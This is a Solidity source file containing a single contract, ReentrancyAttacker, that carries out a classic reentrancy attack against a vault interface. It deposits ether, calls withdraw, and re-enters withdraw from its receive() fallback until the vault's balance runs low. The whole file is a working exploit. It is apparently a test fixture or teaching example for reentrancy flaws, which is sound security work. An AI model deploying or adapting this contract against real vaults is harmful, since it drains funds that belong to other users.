// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

contract ReentrancyAttacker {
    error InvalidAttackValue();

    IVault public immutable vault;

    uint256 private withdrawalAmount;

    constructor(address vaultAddress) {
        vault = IVault(vaultAddress);
    }

    function attack() external payable {
        if (msg.value == 0) revert InvalidAttackValue();

        withdrawalAmount = msg.value;
        vault.deposit{ value: msg.value }();
        vault.withdraw(msg.value);
    }

    receive() external payable {
        if (address(vault).balance >= withdrawalAmount) {
            vault.withdraw(withdrawalAmount);
        }
    }
}
